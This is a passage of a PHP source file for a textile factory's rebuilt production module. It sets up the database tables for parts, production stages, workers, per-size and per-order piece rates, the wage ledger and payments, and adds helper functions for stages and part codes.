<?php
require_once __DIR__ . '/schema_once.php';   // the table check below runs once per version (loads by itself, whatever order files are uploaded in)
/*
  ZAS PRODUCTION — REBUILT FROM SCRATCH.
  ======================================

  Asked for after two days lost to the old module. This replaces the production
  and part screens only. Costing, invoicing, shipments, inventory and everything
  else in the app are untouched and do not know this file exists.

  THREE RULES THIS FILE IS BUILT ON
  ---------------------------------

  1. THE MASTER PRODUCT TABLE IS NOT TOUCHED. `products` is read, never
     dropped, never emptied. Your 26 products stay exactly where they are.

  2. NEW TABLES, NOT REUSED ONES. Every table here is prefixed `zp_`. The old
     production_* and part_library_* tables are left on disk, untouched. That
     means this rebuild starts genuinely empty — no half-migrated rows, no old
     rates leaking in — and if anything is ever needed back from the old data,
     it is still there to read. A rebuild that overwrites the thing it replaces
     cannot be undone; this one can.

  3. THREE STAGES, AND NO PACKING. Cutting, Manual Cutting, Stitching. Dispatch
     is gone, as asked. Manual Cutting is a second cutting line for the special
     case in your layout — it is a real stage, not a label, so its wage is
     counted separately and you can see what hand cutting is costing you.

  Every CREATE is `IF NOT EXISTS` and every ALTER is wrapped, so this file can
  run on every page load forever without ever doing damage.
*/

function zp_ensure_schema(): void {
    static $done = false;
    if ($done) return;
    $done = true;

    if (zas_schema_fresh('zp', [__FILE__])) return;     // checked already for this version: see schema_once.php
    /* ---- THE PRODUCTS TABLE IS READ, NEVER CREATED AND NEVER EMPTIED.
       The only thing done to it is making sure the two columns the CSV round
       trip needs actually exist. Both are additive and nullable, so on a
       database that already has them this does nothing at all. If `products`
       itself were missing, that is a far bigger problem than this module and
       must not be papered over by quietly creating an empty one. */
    try { db()->exec("ALTER TABLE products ADD COLUMN description VARCHAR(255) NULL AFTER name"); } catch (Throwable $e) {}
    try { db()->exec("ALTER TABLE products ADD COLUMN fcl_40hc_qty DECIMAL(12,2) NULL DEFAULT 0"); } catch (Throwable $e) {}

    /* ---- the parts you make: Bed Sheet, Pillow Cover, Packing Bag ---- */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_parts (
        id INT AUTO_INCREMENT PRIMARY KEY,
        part_name VARCHAR(120) NOT NULL,
        uom VARCHAR(20) NOT NULL DEFAULT 'Pc',
        style VARCHAR(80) NULL,
        is_active TINYINT(1) NOT NULL DEFAULT 1,
        created_by INT NULL,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        updated_at DATETIME NULL,
        UNIQUE KEY uniq_part_name (part_name),
        INDEX(is_active)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}

    /* ---- what is done to a part, in order, and what each step pays ----
       seq keeps the order you typed. stage is one of zp_stages().
       A part's FIRST row is always its Cutting row — see zp_save_part_ops(). */
    /* ---- THE STAGES, typed by you, in the order work reaches them ----
       SEEDED EXACTLY ONCE, and only on the very first run. The check is made
       BEFORE the CREATE, because CREATE IF NOT EXISTS cannot tell you whether
       it built the table or found it. Seeding on "empty" instead would bring
       two stages back from the dead every time somebody cleared the list, and
       that is the kind of thing that makes an app feel haunted. */
    $stageTableExisted = false;
    try { db()->query("SELECT 1 FROM zp_stage LIMIT 1"); $stageTableExisted = true; } catch (Throwable $e) {}
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_stage (
        id INT AUTO_INCREMENT PRIMARY KEY,
        seq INT NOT NULL DEFAULT 0,
        name VARCHAR(60) NOT NULL,
        is_active TINYINT(1) NOT NULL DEFAULT 1,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        UNIQUE KEY uniq_stage_name (name),
        INDEX(seq)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}
    if (!$stageTableExisted) {
        try {
            $s = db()->prepare("INSERT INTO zp_stage (seq, name) VALUES (?,?)");
            $s->execute([1, 'Cutting']);
            $s->execute([2, 'Stitching']);
        } catch (Throwable $e) {}
    }

    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_part_ops (
        id INT AUTO_INCREMENT PRIMARY KEY,
        part_id INT NOT NULL,
        seq INT NOT NULL DEFAULT 0,
        stage VARCHAR(60) NULL DEFAULT NULL,
        operation_name VARCHAR(120) NOT NULL,
        rate DECIMAL(12,2) NOT NULL DEFAULT 0,
        is_active TINYINT(1) NOT NULL DEFAULT 1,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        INDEX(part_id), INDEX(stage)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}
    /* THE STAGE IS HELD BY ID, NOT BY ITS SPELLING — that is what makes
       renaming a stage safe. The older `stage` text column is still written
       alongside it so the screens not yet converted keep reading; the id is
       what every rule is decided on. */
    try { db()->exec("ALTER TABLE zp_part_ops ADD COLUMN stage_id INT NULL DEFAULT NULL AFTER part_id"); } catch (Throwable $e) {}
    /* WIDENED FROM VARCHAR(20), AND THAT WAS A REAL BUG WAITING.
       A stage name may be 60 characters. Written into a 20-character column,
       "Second Stitching Line Overlock" would have been CUT SHORT — silently in
       loose mode, and the shortened text then matches no stage at all. It is the
       same silent-truncation failure as the old ENUM, one column along. The
       default is dropped with it: a row's stage comes from stage_id, and a
       column that quietly fills itself in with a stage name is not a default,
       it is a guess. */
    zas_modify_if_needed('zp_part_ops', 'stage', 'varchar(60)', true, "ALTER TABLE zp_part_ops MODIFY stage VARCHAR(60) NULL DEFAULT NULL");
    try { db()->exec("CREATE INDEX idx_zpo_stage ON zp_part_ops (stage_id)"); } catch (Throwable $e) {}

    /* ---- THE SHARED SIZE LIST lives in product_sizes, which Costing, Proforma
       and fourteen other files already read. Two columns are added to it, both
       nullable, so no existing row anywhere can be rejected:
         sort_order         so Product Master can order the list
         product_size_id    on proforma_items, so an order line REMEMBERS which
                            size it is instead of being matched back by text ---- */
    try { db()->exec("ALTER TABLE product_sizes ADD COLUMN sort_order INT NOT NULL DEFAULT 0"); } catch (Throwable $e) {}
    try { db()->exec("ALTER TABLE proforma_items ADD COLUMN product_size_id INT NULL DEFAULT NULL"); } catch (Throwable $e) {}
    try { db()->exec("CREATE INDEX idx_pi_size ON proforma_items (product_size_id)"); } catch (Throwable $e) {}

    /* ---- the OLD production-only size table. Nothing reads it any more; it is
       kept on disk untouched because it is the only record of what was typed
       before the two lists were merged. ---- */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_sizes (
        id INT AUTO_INCREMENT PRIMARY KEY,
        product_id INT NOT NULL,
        size_label VARCHAR(60) NOT NULL,
        sort_order INT NOT NULL DEFAULT 0,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        UNIQUE KEY uniq_product_size (product_id, size_label),
        INDEX(product_id)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}

    /* ---- which parts go into a product ---- */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_product_parts (
        id INT AUTO_INCREMENT PRIMARY KEY,
        product_id INT NOT NULL,
        part_id INT NOT NULL,
        sort_order INT NOT NULL DEFAULT 0,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        UNIQUE KEY uniq_product_part (product_id, part_id),
        INDEX(product_id)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}

    /* ---- HOW MANY of that part go into ONE set, per size.
       This is the grid in your layout: Double pillow = 2, Sheet = 1.
       A missing row means 1, not 0 — see zp_qty_map(). A part that is in the
       product is in it at least once; storing that as a blank would make a
       product silently produce nothing. */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_part_qty (
        id INT AUTO_INCREMENT PRIMARY KEY,
        product_id INT NOT NULL,
        part_id INT NOT NULL,
        size_id INT NOT NULL,
        qty DECIMAL(10,2) NOT NULL DEFAULT 1,
        UNIQUE KEY uniq_ppq (product_id, part_id, size_id),
        INDEX(product_id)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}

    /* ---- A RATE THAT IS DIFFERENT FOR ONE SIZE ----
       Deliberately the SAME SHAPE as zp_part_qty above: product + thing + size,
       and NO ROW MEANS THE DEFAULT. There, the default is 1 per set; here it is
       the operation's own rate on zp_part_ops. An empty table therefore behaves
       exactly as the app did before this existed, which is what makes adding it
       safe.

       WHY THE KEY CARRIES product_id WHEN part_op_id ALREADY IMPLIES A PART.
       A part is a shared library row — zp_parts.part_name is UNIQUE, so "Flat
       Sheet" is ONE row used by every product that has one. Its rate is shared
       on purpose. A SIZE, though, belongs to exactly one product, so keying on
       the size alone would already scope this to a product. product_id is
       carried anyway so "what has this product overridden?" needs no join and
       cleanup is one DELETE — the same reasons zp_part_qty carries it.

       A King flat sheet has more running metres of seam than a Single, so it
       genuinely costs more to overlock. That is the case this exists for; it
       is NOT for pieces-per-set, which zp_part_qty already handles. */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_op_rate (
        id INT AUTO_INCREMENT PRIMARY KEY,
        product_id INT NOT NULL,
        part_op_id INT NOT NULL,
        size_id INT NOT NULL,
        rate DECIMAL(12,2) NOT NULL,
        created_by INT NULL,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        updated_at DATETIME NULL,
        UNIQUE KEY uniq_por (product_id, part_op_id, size_id),
        INDEX(product_id), INDEX(size_id)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}

    /* ---- the people on the machines ---- */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_workers (
        id INT AUTO_INCREMENT PRIMARY KEY,
        worker_code VARCHAR(20) NOT NULL,
        worker_name VARCHAR(120) NOT NULL,
        department VARCHAR(60) NULL,
        is_active TINYINT(1) NOT NULL DEFAULT 1,
        created_by INT NULL,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        UNIQUE KEY uniq_worker_code (worker_code),
        INDEX(worker_name)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}
    /* A WORKER CODE IS AN EMPLOYEE NUMBER FROM SOMEWHERE ELSE, and somewhere
       else does not ask us how long its numbers may be. VARCHAR(20) was
       chosen when the only codes were the W001 this screen gives out; a real
       HR employee number is longer, and 20 characters is a trap rather than
       a limit:

         MySQL outside strict mode CUTS a long value to fit and says nothing.
         Two people whose numbers differ only after the twentieth character
         then become the same code — and the unique key means the second one
         simply fails to import, with a message blaming a collision that the
         truncation itself created.

       Widened to 40, which is longer than any employee number anybody has
       ever shown me, and ZP_CODE_MAX below refuses anything longer rather
       than trusting the database to complain. utf8mb4 VARCHAR(40) is 160
       bytes of index, nowhere near any limit. */
    zas_modify_if_needed('zp_workers', 'worker_code', 'varchar(40)', false, "ALTER TABLE zp_workers MODIFY worker_code VARCHAR(40) NOT NULL");

    /* ============================================================
       SET WORK — the jobs done to the whole set, not to any one part
       ============================================================

       Folding, matching, poly bag, hangtag, carton, tape. It is work on the
       SET, and until now an operation could only belong to a PART, so that
       pay was either never booked or stuck onto some part it was never done
       to — and Costing priced a set on part work alone, which understated
       every quote by the whole of its packing labour.

       THE PRODUCT GIVES THE LIST; AN ORDER MAY TAKE ITS OWN COPY.

       zp_set_ops       what this product normally needs. Typed once.
       zp_line_set_ops  one order LINE's own version of that list, and it
                        exists ONLY for the lines somebody pressed the button
                        on. No rows means the line follows the product, which
                        is why nothing has to be migrated and why nine orders
                        in ten need no typing at all.

       WHY THE COPY IS PER LINE AND NOT PER ORDER. One proforma can carry a
       comforter set and a sheet set. Set work belongs to a product, so a
       list hung on the order would have to guess which of them it meant. */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_set_ops (
        id INT AUTO_INCREMENT PRIMARY KEY,
        product_id INT NOT NULL,
        seq INT NOT NULL DEFAULT 0,
        stage_id INT NULL DEFAULT NULL,
        operation_name VARCHAR(120) NOT NULL,
        rate DECIMAL(12,2) NOT NULL DEFAULT 0,
        is_active TINYINT(1) NOT NULL DEFAULT 1,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        INDEX(product_id), INDEX(stage_id)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}

    /* set_op_id says where a line came from:
         a number — it came from the product's list, kept, possibly re-rated,
                    possibly switched off with is_active=0
         NULL     — it was added for this order and exists nowhere else
       SWITCHED OFF, NEVER DELETED. Dropping the row would make the line
       follow the product again on the next read, which is the opposite of
       what "not on this order" means. */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_line_set_ops (
        id INT AUTO_INCREMENT PRIMARY KEY,
        proforma_item_id INT NOT NULL,
        set_op_id INT NULL DEFAULT NULL,
        seq INT NOT NULL DEFAULT 0,
        stage_id INT NULL DEFAULT NULL,
        operation_name VARCHAR(120) NOT NULL,
        rate DECIMAL(12,2) NOT NULL DEFAULT 0,
        is_active TINYINT(1) NOT NULL DEFAULT 1,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        INDEX(proforma_item_id), INDEX(set_op_id)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}

    /* A RATE THAT IS DIFFERENT FOR ONE SIZE, for set work.
       Same shape as zp_op_rate for parts — and it has to be its OWN table
       rather than a `kind` column on that one, because zp_part_ops.id and
       zp_set_ops.id are two independent id spaces. One row keyed (product,
       op, size) with no way to tell which op it meant is the kind of
       collision that pays the wrong rate and is never traced. */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_set_op_rate (
        id INT AUTO_INCREMENT PRIMARY KEY,
        product_id INT NOT NULL,
        set_op_id INT NOT NULL,
        size_id INT NOT NULL,
        rate DECIMAL(12,2) NOT NULL,
        created_by INT NULL,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        updated_at DATETIME NULL,
        UNIQUE KEY uniq_sor (product_id, set_op_id, size_id),
        INDEX(product_id), INDEX(size_id)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}

    /* WHICH TABLE op_id POINTS AT.
       zp_part_ops, zp_set_ops and zp_line_set_ops each number their rows
       from 1, so op_id alone stopped being unique the moment set work
       existed. 'part' is the default, so EVERY row already in the ledger
       keeps exactly the meaning it has today and nothing needs migrating. */
    try { db()->exec("ALTER TABLE zp_entries ADD COLUMN op_kind VARCHAR(8) NOT NULL DEFAULT 'part' AFTER op_id"); } catch (Throwable $e) {}
    try { db()->exec("CREATE INDEX idx_opkind ON zp_entries (op_kind, op_id)"); } catch (Throwable $e) {}

    /* ---- WHICH STAGES A WORKER ACTUALLY WORKS ----
       On a floor of three hundred people, offering all three hundred for a
       piping job is not a list, it is a haystack. A worker may be allotted any
       number of stages and the entry screen then offers those people first.

       NO ROW MEANS EVERY STAGE, NOT NO STAGE. This is the whole reason the
       table is safe to add: the day it ships it is empty, so every worker is
       offered exactly as they are today, and the short list appears person by
       person as you fill it in. The opposite default would hide your entire
       floor the moment the file was uploaded.

       The stage is held by id, like everywhere else in this module, so
       renaming a stage never loses an allotment. */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_worker_stage (
        id INT AUTO_INCREMENT PRIMARY KEY,
        worker_id INT NOT NULL,
        stage_id INT NOT NULL,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        UNIQUE KEY uniq_ws (worker_id, stage_id),
        INDEX(worker_id), INDEX(stage_id)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}

    /* ---- NOT PRODUCTION: taken off the Production Workers list (owner,
       28 Nov 2026: "remove some emp names from list which are not production
       workers"). Production's own decision, like the stages: the person stays
       in People Finance, every wage already booked stays theirs, and one
       "Put back" undoes it. A removed person has no stage and is not offered
       on Daily Entry. */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_worker_hidden (
        worker_id INT NOT NULL PRIMARY KEY,
        hidden_by INT NULL,
        hidden_at DATETIME DEFAULT CURRENT_TIMESTAMP
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}

    /* ---- the wage ledger ----
       rate_applied IS A SNAPSHOT AND IS NEVER RECALCULATED. The rate that was
       in force the moment this was booked is frozen onto the row. Change a rate
       tomorrow and every wage already paid stays exactly as it was paid. This
       single column is what makes the rate history safe to edit.

       status: 'active' or 'cancelled'. NOTHING IS EVER DELETED from this
       table — a cancelled entry keeps its row so the correction is visible. */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_entries (
        id INT AUTO_INCREMENT PRIMARY KEY,
        entry_date DATE NOT NULL,
        worker_id INT NOT NULL,
        proforma_id INT NULL,
        proforma_item_id INT NULL,
        product_id INT NOT NULL,
        part_id INT NULL,
        op_id INT NOT NULL,
        stage_id INT NULL,
        stage VARCHAR(60) NULL,
        qty DECIMAL(12,2) NOT NULL,
        rate_applied DECIMAL(12,2) NOT NULL,
        amount DECIMAL(14,2) NOT NULL,
        status VARCHAR(12) NOT NULL DEFAULT 'active',
        note VARCHAR(255) NULL,
        created_by INT NULL,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        cancelled_by INT NULL,
        cancelled_at DATETIME NULL,
        cancel_reason VARCHAR(255) NULL,
        INDEX(entry_date), INDEX(worker_id), INDEX(product_id),
        INDEX(op_id), INDEX(status), INDEX(proforma_item_id)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}
    /* THE WAGE LEDGER CARRIES THE STAGE BY ID TOO, and for the same reason as
       the operations: a paid wage must still know which stage it was paid for
       after that stage is renamed. The text column beside it was VARCHAR(20),
       which would have quietly cut any stage name longer than twenty letters
       and left the wage filed under a stage that matches nothing. */
    try { db()->exec("ALTER TABLE zp_entries ADD COLUMN stage_id INT NULL DEFAULT NULL AFTER op_id"); } catch (Throwable $e) {}
    zas_modify_if_needed('zp_entries', 'stage', 'varchar(60)', true, "ALTER TABLE zp_entries MODIFY stage VARCHAR(60) NULL DEFAULT NULL");
    try { db()->exec("CREATE INDEX idx_zpe_stage ON zp_entries (stage_id)"); } catch (Throwable $e) {}

    /* ---- one order pays a different rate for one operation ---- */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_order_rates (
        id INT AUTO_INCREMENT PRIMARY KEY,
        proforma_id INT NOT NULL,
        op_id INT NOT NULL,
        rate DECIMAL(12,2) NOT NULL,
        reason VARCHAR(255) NOT NULL,
        created_by INT NULL,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        UNIQUE KEY uniq_order_op (proforma_id, op_id)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}

    /* ---- every rate that ever moved, and who moved it ---- */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_rate_log (
        id INT AUTO_INCREMENT PRIMARY KEY,
        op_id INT NULL,
        proforma_id INT NULL,
        part_name VARCHAR(120) NULL,
        operation_name VARCHAR(120) NULL,
        old_rate DECIMAL(12,2) NULL,
        new_rate DECIMAL(12,2) NOT NULL,
        reason VARCHAR(255) NULL,
        user_id INT NULL,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        INDEX(op_id), INDEX(created_at)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}

    /* ---- ASSEMBLY: parts turned into finished sets ----
       Two tables. The header is one act of assembly; the lines say which
       parts it consumed and — the point of the whole thing — which ORDER
       LINE each piece was made on, so a bed sheet cut for PI-2291 can be
       packed into a set for PI-2304 and still be traceable. */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_assembly (
        id INT AUTO_INCREMENT PRIMARY KEY,
        made_date DATE NOT NULL,
        product_id INT NOT NULL,
        size_label VARCHAR(60) NOT NULL,
        sets_made DECIMAL(12,2) NOT NULL,
        proforma_item_id INT NULL,
        note VARCHAR(255) NULL,
        status VARCHAR(12) NOT NULL DEFAULT 'active',
        created_by INT NULL,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        cancelled_by INT NULL,
        cancelled_at DATETIME NULL,
        cancel_reason VARCHAR(255) NULL,
        INDEX(made_date), INDEX(product_id), INDEX(status), INDEX(proforma_item_id)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}

    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_assembly_parts (
        id INT AUTO_INCREMENT PRIMARY KEY,
        assembly_id INT NOT NULL,
        part_id INT NOT NULL,
        size_label VARCHAR(60) NOT NULL,
        from_item_id INT NULL,
        qty DECIMAL(12,2) NOT NULL,
        INDEX(assembly_id), INDEX(part_id), INDEX(from_item_id)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}

    /* ---- what a worker has been PAID ----
       The other half of a wage. zp_entries says what was earned; this says
       what was handed over. Nothing else: no accounts, no vouchers, no
       double entry. "just deal financie for workers only against production
       so simple pay cash system very simple worker ledger". */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_pay (
        id INT AUTO_INCREMENT PRIMARY KEY,
        pay_date DATE NOT NULL,
        worker_id INT NOT NULL,
        amount DECIMAL(14,2) NOT NULL,
        note VARCHAR(255) NULL,
        status VARCHAR(12) NOT NULL DEFAULT 'active',
        created_by INT NULL,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        cancelled_by INT NULL,
        cancelled_at DATETIME NULL,
        cancel_reason VARCHAR(255) NULL,
        INDEX(pay_date), INDEX(worker_id), INDEX(status)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}

    /* ---- ONE ORDER LINE PAYS DIFFERENTLY (owner, 26 Nov 2026): the same
       product on two proforma lines at two sale prices. Most specific wins:
       this line, then this order, then the size, then the standard. ---- */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_line_rates (
        id INT AUTO_INCREMENT PRIMARY KEY,
        proforma_id INT NOT NULL,
        proforma_item_id INT NOT NULL,
        op_id INT NOT NULL,
        rate DECIMAL(12,2) NOT NULL,
        reason VARCHAR(255) NOT NULL,
        created_by INT NULL,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        UNIQUE KEY uniq_line_op (proforma_item_id, op_id),
        INDEX(proforma_id)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}

    /* ---- AN OPERATION THIS ORDER (item 0) OR ONE LINE DOES NOT NEED: it
       leaves the work list, the stage flow and the cost for that order/line.
       Work already booked on it stays paid. ---- */
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_op_skip (
        id INT AUTO_INCREMENT PRIMARY KEY,
        proforma_id INT NOT NULL,
        proforma_item_id INT NOT NULL DEFAULT 0,
        op_id INT NOT NULL,
        reason VARCHAR(255) NOT NULL,
        created_by INT NULL,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        UNIQUE KEY uniq_skip (proforma_id, proforma_item_id, op_id)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}

    /* ---- AN EXTRA OPERATION FOR ONE ORDER (or one line of it): a real
       operation row, so a wage booked on it is filed, named and reported like
       any other — but it belongs to that order only and never shows on the
       part itself or on any other order. ---- */
    try { db()->exec("ALTER TABLE zp_part_ops ADD COLUMN only_proforma_id INT NULL DEFAULT NULL"); } catch (Throwable $e) {}
    try { db()->exec("ALTER TABLE zp_part_ops ADD COLUMN only_item_id INT NOT NULL DEFAULT 0"); } catch (Throwable $e) {}
    try { db()->exec("CREATE INDEX idx_zpo_only ON zp_part_ops (only_proforma_id)"); } catch (Throwable $e) {}

    /* ---- A SPLIT RATE (owner, 26 Nov 2026): one operation pays by quantity —
       the first 1,000 pieces at 4.00, the rest at 4.25. Counted on the pieces
       produced for the whole order (item 0) or for one line. qty NULL = the
       rest. Each booking is priced by where the running count stands, and one
       that crosses a step is booked as two entries. ---- */
    /* A LIMITED QUANTITY (owner, 27 Nov 2026): an operation or set job added
       for a few pieces only — washing the stained ones — carries how many.
       NULL = the full quantity, as before. A limited job never holds back
       the next stage: packing does not wait for the stain wash. */
    try { db()->exec("ALTER TABLE zp_part_ops ADD COLUMN limit_qty DECIMAL(12,2) NULL DEFAULT NULL"); } catch (Throwable $e) {}
    try { db()->exec("ALTER TABLE zp_line_set_ops ADD COLUMN limit_qty DECIMAL(12,2) NULL DEFAULT NULL"); } catch (Throwable $e) {}
    try { db()->exec("CREATE TABLE IF NOT EXISTS zp_rate_tiers (
        id INT AUTO_INCREMENT PRIMARY KEY,
        proforma_id INT NOT NULL,
        proforma_item_id INT NOT NULL DEFAULT 0,
        op_id INT NOT NULL,
        seq INT NOT NULL DEFAULT 0,
        qty DECIMAL(12,2) NULL,
        rate DECIMAL(12,2) NOT NULL,
        reason VARCHAR(255) NOT NULL,
        created_by INT NULL,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        INDEX(proforma_id, op_id)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"); } catch (Throwable $e) {}
    zas_schema_mark('zp', [__FILE__]);
}

/* ============================================================
   STAGES
   ============================================================

   Three, and no packing step. Cutting is where a part starts and is what sets
   its production limit. Manual Cutting is the second cutting line from your
   layout — hand cutting for the odd shape — kept as its OWN stage rather than
   a second row called "Cutting", so that at the end of the month you can see
   what hand cutting cost you without unpicking it from machine cutting.
   Stitching is everything after. */
/* ============================================================
   STAGES — YOUR WORDS, YOUR ORDER
   ============================================================

   These used to be three words written into this line: Cutting, Manual Cutting,
   Stitching. That was the mistake behind most of the trouble — the factory
   works how it works, and every time it did not match, the code had to change.
   Worse, the old costing table only ever accepted three specific words, so a
   fourth was thrown away without an error.

   Now you type them, on the Production Stages screen, and they live in zp_stage.

   POSITION CARRIES THE ONLY RULE. The stage at the top makes the pieces — not
   because of what it is called, but because it is first. It is limited by the
   order quantity. Everything below it can only be booked on pieces that already
   exist, which is what stops 500 being stitched when 300 were cut.

   Names carry no rule at all, so renaming one never moves a wage: work is
   booked against the stage's id, never against its spelling. */

function zp_stage_all(bool $activeOnly = false): array {
    zp_ensure_schema();
    static $cache = [];
    $k = $activeOnly ? 'on' : 'all';
    if (isset($cache[$k])) return $cache[$k];
    $sql = "SELECT * FROM zp_stage" . ($activeOnly ? " WHERE is_active=1" : "") . " ORDER BY seq, id";
    try { $cache[$k] = db()->query($sql)->fetchAll(); } catch (Throwable $e) { $cache[$k] = []; }
    return $cache[$k];
}

/* THE STAGE THAT MAKES THE PIECES = the first ACTIVE one.
   Active matters: a stage switched off is not part of the flow any more, and
   treating a dead row as the piece-maker would cap every later stage at zero. */
function zp_stage_first(): ?array {
    $on = zp_stage_all(true);
    return $on ? $on[0] : null;
}
function zp_stage_first_id(): int { $f = zp_stage_first(); return $f ? (int)$f['id'] : 0; }
function zp_stage_is_first(int $stageId): bool { return $stageId > 0 && $stageId === zp_stage_first_id(); }

function zp_stage_by_id(int $id): ?array {
    foreach (zp_stage_all() as $s) if ((int)$s['id'] === $id) return $s;
    return null;
}
/* A STAGE THAT WAS DELETED STILL HAS TO PRINT SOMETHING. Returning '' would
   make a paid wage look like it belonged to no stage at all. */
function zp_stage_name(int $id): string {
    $s = zp_stage_by_id($id);
    return $s ? (string)$s['name'] : '(removed stage)';
}

/* THE STAGE BEFORE THIS ONE — the thing that limits it.
   Null for the first stage, which is limited by the order instead. */
function zp_stage_prev(int $stageId): ?array {
    $on = zp_stage_all(true);
    foreach ($on as $i => $s) if ((int)$s['id'] === $stageId) return $i > 0 ? $on[$i - 1] : null;
    return null;
}

/* ---- the screens that have not been converted yet still speak in names ----
   These two keep every unconverted screen correct under the new model without
   editing it: the dropdowns now list YOUR stages, and "is this the one that
   makes the pieces" is answered by position instead of by the word 'Cutting'. */
function zp_stages(): array { return array_column(zp_stage_all(true), 'name'); }

function zp_is_cutting(string $stage): bool {
    $f = zp_stage_first();
    return $f !== null && mb_strtolower(trim($stage)) === mb_strtolower((string)$f['name']);
}

/* An unknown stage name snaps to the SECOND stage, not the first. Guessing the
   first would quietly hand a row the power to create pieces. */
function zp_stage_clean(?string $s): string {
    $s = trim((string)$s);
    $on = zp_stage_all(true);
    foreach ($on as $r) if (mb_strtolower($r['name']) === mb_strtolower($s)) return (string)$r['name'];
    if (isset($on[1])) return (string)$on[1]['name'];
    return $on ? (string)$on[0]['name'] : '';
}

/* The id behind a typed or posted stage name — '' when it matches nothing, so
   a caller must decide, rather than being handed a silent default. */
function zp_stage_id_for(?string $name): int {
    $name = mb_strtolower(trim((string)$name));
    if ($name === '') return 0;
    foreach (zp_stage_all() as $s) if (mb_strtolower($s['name']) === $name) return (int)$s['id'];
    return 0;
}

/* ============================================================
   PART CODES — P001, P002, ...
   ============================================================

   The code is DERIVED from the id, never stored. A stored code is one more
   thing to keep unique, to renumber, and to get wrong; the id is already
   unique and already permanent. P001 is simply how id 1 is written down. */
function zp_part_code(int $id): string { return 'P' . str_pad((string)$id, 3, '0', STR_PAD_LEFT); }

/* Accepts P001, p1, #1 or 1 — because people type all four. */
function zp_part_id_from(string $s): int {
    $s = trim($s);
    if ($s === '') return 0;
    if (preg_match('/^[Pp#]?0*(\d+)$/', $s, $m)) return (int)$m[1];
    return 0;
}

/* ============================================================
   PARTS
   ============================================================ */

function zp_parts(bool $activeOnly = false): array {
    zp_ensure_schema();
    $sql = "SELECT * FROM zp_parts" . ($activeOnly ? " WHERE is_active=1" : "") . " ORDER BY id";
    try { return db()->query($sql)->fetchAll(); } catch (Throwable $e) { return []; }
}

function zp_part(int $id): ?array {
    if ($id <= 0) return null;
    zp_ensure_schema();
    $st = db()->prepare("SELECT * FROM zp_parts WHERE id=?");
    $st->execute([$id]);
    $r = $st->fetch();
    return $r ?: null;
}

/* Returns [ok, id, error]. A duplicate NAME is refused rather than silently
   creating a second "Bed Sheet" that half your products point at. */
